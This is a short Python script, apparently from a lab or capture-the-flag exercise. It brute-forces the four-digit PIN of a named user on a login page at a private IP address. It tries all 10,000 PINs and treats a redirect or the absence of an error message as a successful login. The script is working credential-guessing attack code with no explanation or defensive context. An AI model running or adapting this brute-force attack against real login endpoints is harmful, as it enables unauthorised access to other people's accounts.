#!/usr/bin/env python3
import requests
import sys

target = "http://10.10.100.234:8080/login"
users = ["bob.martinez"]

session = requests.Session()

for user in users:
    print(f"[*] Bruting user: {user}", flush=True)
    for pin_int in range(10000):
        pin = f"{pin_int:04d}"
        resp = session.post(target, data={"username": user, "pin": pin}, allow_redirects=False)
        # Success = redirect (302) or different content length
        if resp.status_code == 302:
            print(f"[+] FOUND (302): {user}:{pin}")
            print(f"    Location: {resp.headers.get('Location','')}")
            sys.exit(0)
        if "Invalid username or PIN" not in resp.text:
            print(f"[+] FOUND (no-error): {user}:{pin}")
            print(f"    Response snippet: {resp.text[:300]}")
            sys.exit(0)
        if pin_int % 2500 == 0:
            print(f"    Progress: {pin_int}/9999", flush=True)

print("[-] No valid PIN found")
